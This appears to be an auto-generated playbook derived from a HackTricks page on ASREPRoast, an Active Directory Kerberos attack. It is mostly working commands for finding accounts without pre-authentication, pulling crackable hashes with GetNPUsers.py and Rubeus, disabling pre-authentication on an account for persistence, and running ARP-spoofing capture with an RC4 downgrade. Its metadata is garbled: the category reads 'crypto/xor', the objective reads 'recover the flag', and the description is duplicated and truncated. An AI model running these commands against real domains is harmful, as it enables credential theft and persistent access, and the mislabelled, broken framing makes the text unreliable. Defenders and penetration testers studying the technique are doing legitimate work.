# ASREPRoast

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-42A92CF669937586`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/asreproast.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/asreproast.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `xor`
**Platform:** Unknown
**Difficulty:** 

## Description

ASREPRoast is a security attack that exploits users who lack the Kerberos pre-authentication required attribute. Essentially, this vulnerability allows attackers to request authentication for a user from the Domain Controller (DC) without needing the user's password. The DC then responds with a message encrypted with the user's password-derived key, which attackers can attempt to crack offline to discover the user's password. The main requirements for this attack are: Lack of Kerberos pre-authentication: Target users must not have this security feature enabled. Connection to the Domain Controller (DC): Attackers need access to the DC to send requests and receive encrypted messages. Optional

## Concept

ASREPRoast is a security attack that exploits users who lack the Kerberos pre-authentication required attribute. Essentially, this vulnerability allows attackers to request authentication for a user from the Domain Controller (DC) without needing the user's password. The DC then responds with a message encrypted with the user's password-derived key, which attackers can attempt to crack offline to discover the user's password. The main requirements for this attack are: Lack of Kerberos pre-authentication: Target users must not have this security feature enabled. Connection to the Domain Controller (DC): Attackers need access to the DC to send requests and receive encrypted messages. Optional

## Objective

Reproduce the documented solution for ASREPRoast and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumerating vulnerable users (need domain credentials)
- Enumerating vulnerable users (need domain credentials) (command 2)
- Request AS\_REP message
- Request AS\_REP message (command 2)

## Tools

python, hashcat, john

## Phases

### enumeration: Enumerating vulnerable users (need domain credentials)

{% code title="Using Windows" %} {% code title="Using Linux" %}

```bash
Get-DomainUser -PreauthNotRequired -verbose #List vuln users using PowerView
```

### enumeration: Enumerating vulnerable users (need domain credentials) (command 2)

{% code title="Using Windows" %} {% code title="Using Linux" %}

```bash
bloodyAD -u user -p 'totoTOTOtoto1234*' -d crash.lab --host {target_ip} get search --filter '(&(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))' --attr sAMAccountName
```

### analysis: Request AS\_REP message

{% code title="Using Linux" %} {% code title="Using Windows" %} {% hint style="warning" %} AS-REP Roasting with Rubeus will generate a 4768 with an encryption type of 0x17 and preauth type of 0. {% endhint %}

```bash
#Try all the usernames in usernames.txt
python GetNPUsers.py jurassic.park/ -usersfile usernames.txt -format hashcat -outputfile hashes.asreproast
#Use domain creds to extract targets and target them
python GetNPUsers.py jurassic.park/triceratops:Sh4rpH0rns -request -format hashcat -outputfile hashes.asreproast
```

### analysis: Request AS\_REP message (command 2)

{% code title="Using Linux" %} {% code title="Using Windows" %} {% hint style="warning" %} AS-REP Roasting with Rubeus will generate a 4768 with an encryption type of 0x17 and preauth type of 0. {% endhint %}

```bash
.\Rubeus.exe asreproast /format:hashcat /outfile:hashes.asreproast [/user:username]
Get-ASREPHash -Username VPN114user -verbose #From ASREPRoast.ps1 (https://github.com/HarmJ0y/ASREPRoast)
```

### post_exploitation: Persistence

Force preauth not required for a user where you have GenericAll permissions (or permissions to write properties): {% code title="Using Windows" %} {% code title="Using Linux" %}

```bash
Set-DomainObject -Identity  -XOR @{useraccountcontrol=4194304} -Verbose
```

### post_exploitation: Persistence (command 2)

Force preauth not required for a user where you have GenericAll permissions (or permissions to write properties): {% code title="Using Windows" %} {% code title="Using Linux" %}

```bash
bloodyAD -u user -p 'totoTOTOtoto1234*' -d crash.lab --host {target_ip} add uac -f DONT_REQ_PREAUTH
```

### analysis: ASREProast without credentials

An attacker can use a man-in-the-middle position to capture AS-REP packets as they traverse the network without relying on Kerberos pre-authentication being disabled. It therefore works for all users on the VLAN.\ ASRepCatcher allows us to do so. Moreover, the tool forces client workstations to use RC4 by altering the Kerberos negotiation.

```bash
# Actively acting as a proxy between the clients and the DC, forcing RC4 downgrade if supported
ASRepCatcher relay -dc $DC_IP

# Disabling ARP spoofing, the mitm position must be obtained differently
ASRepCatcher relay -dc $DC_IP --disable-spoofing

# Passive listening of AS-REP packets, no packet alteration
ASRepCatcher listen
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/asreproast.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/asreproast.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
